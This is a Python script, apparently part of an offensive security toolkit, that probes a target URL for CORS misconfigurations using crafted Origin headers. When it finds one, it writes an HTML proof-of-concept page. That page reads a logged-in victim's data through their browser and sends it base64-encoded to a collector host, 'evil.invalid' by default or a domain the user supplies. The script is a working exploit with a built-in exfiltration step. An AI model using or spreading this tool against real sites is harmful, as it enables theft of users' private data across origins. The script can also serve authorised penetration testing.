#!/usr/bin/env python3
"""offensive-cors - misconfiguration detector with working PoC.

Tests reflected origin, null, suffix/prefix match, scheme downgrade and wildcard
with credentials, then writes an HTML page that reads the victim's data through
the browser when the misconfiguration is real.
"""
import argparse
import os
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

POCT = """<!doctype html>
<html><body><h1>wait</h1>
<pre id="out"></pre>
<script>
fetch("{target}", {{credentials:"include"}})
  .then(r => r.text())
  .then(t => {{
     document.getElementById('out').textContent = t.slice(0,4000);
     fetch("https://{collector}/?d=" + encodeURIComponent(btoa(t.slice(0,4000))));
  }})
  .catch(e => document.getElementById('out').textContent = "blocked: " + e);
</script>
</body></html>
"""


def run(a):
    log.banner("cors")
    url = a.url if "://" in a.url else "https://" + a.url
    host = urllib.parse.urlparse(url).hostname or url
    tests = [
        ("reflected", "https://evil.invalid"),
        ("null", "null"),
        ("suffix", f"https://evil.{host}"),
        ("prefix", f"https://{host}.evil.invalid"),
        ("downgrade", url.replace("https://", "http://", 1)),
        ("localhost", "http://localhost"),
        ("sub", f"https://sub.{host}"),
        ("uppercase", "https://EVIL.INVALID"),
    ]
    hits = []
    for name, origin in tests:
        r = net.get(url, headers={"Origin": origin}, timeout=a.timeout)
        acao = r.h("access-control-allow-origin")
        acac = r.h("access-control-allow-credentials")
        if not acao:
            continue
        reflected = acao == origin
        wildcard_creds = acao == "*" and acac.lower() == "true"
        if reflected or wildcard_creds:
            sev = "KRITIS" if acac.lower() == "true" else "terbuka"
            log.ok(f"{name:<10} ACAO={acao} ACAC={acac or '-'} -> {sev}")
            hits.append((name, acao, acac or "-"))
        else:
            log.info(f"{name:<10} ACAO={acao}")

    if a.poc and hits:
        name, acao, acac = hits[0]
        origin = "null" if name == "null" else acao
        html = POCT.replace("{target}", url).replace("{collector}", a.collector or "evil.invalid")
        open(a.poc, "w").write(html)
        log.ok(f"PoC -> {a.poc}")
        log.info(f"host di origin {origin}, buka di browser yang sudah login ke target")
        log.info("kalau respons muncul di <pre>, data lintas-origin benar-benar terbaca")

    if not hits:
        log.warn("nol misconfig CORS terdeteksi")
    if a.evidence and hits:
        log.save(a.evidence, "cors.txt", "\n".join("\t".join(h) for h in hits))
    return 0


def add_args(p):
    p.add_argument("--url", required=True)
    p.add_argument("--poc", default="", help="tulis PoC HTML ke path ini")
    p.add_argument("--collector", default="", help="domain buat terima hasil")
    p.add_argument("--timeout", type=float, default=12)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_cors", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
